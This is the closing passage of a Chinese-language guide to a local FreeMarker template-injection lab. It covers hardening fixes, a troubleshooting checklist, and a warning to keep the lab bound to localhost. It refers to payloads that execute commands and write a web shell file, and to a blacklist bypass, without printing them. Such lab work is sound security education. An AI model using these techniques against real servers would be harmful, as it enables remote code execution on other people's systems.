## 7. 修复与排查

### 修复方向

- **换 resolver**：`cfg.setNewBuiltinClassResolver(TemplateClassResolver.ALLOWS_NOTHING_RESOLVER)`，
  这是最直接的一刀，断掉 `?new` 实例化任意类
- **关 `?api`**：`cfg.setAPIBuiltinEnabled(false)`，堵住从对象反射拿 Java 类
- **最小权限**：跑 FreeMarker 的容器不要用 root，webroot 挂载成只读
  （L4 的写文件就做不到）
- **输入不进模板源码**：最根本的修复——用户数据只作为 `${name}` 的**数据值**
  传入 `dataModel`，永远不拼进模板字符串本身

### 排查清单

- 服务起不来：`docker logs freemarker-ssti-app`，常见是 Maven 拉 jar 失败
- 编译报错 `cannot find symbol: TemplateClassResolver`：它在 `freemarker.core` 包，
  不是 `freemarker.template`（已踩过）
- L4 回显空但文件没落地：先看 `Execute` 丢弃了 stderr，手动进容器跑一次 payload
  里的 shell 命令看错误；最常见是 `>` 后面插了 IFS（第 5 节错误 4）
- 回归「全过」但可疑：先删掉 `app/webroot/shell.ftl` 再跑，排除历史文件假阳性
- 黑名单绕过不生效：检查是不是把 `?new` 也删了（那样是语法崩，不是绕过失败）

---

## 8. 边界

所有端口只绑 `127.0.0.1`，别改成 `0.0.0.0`。L1b/L2/L3/L4 的 payload 是真能在
容器里执行命令、往磁盘写文件的——仅在你自己机器上练，不要放进多人可访问的网络。
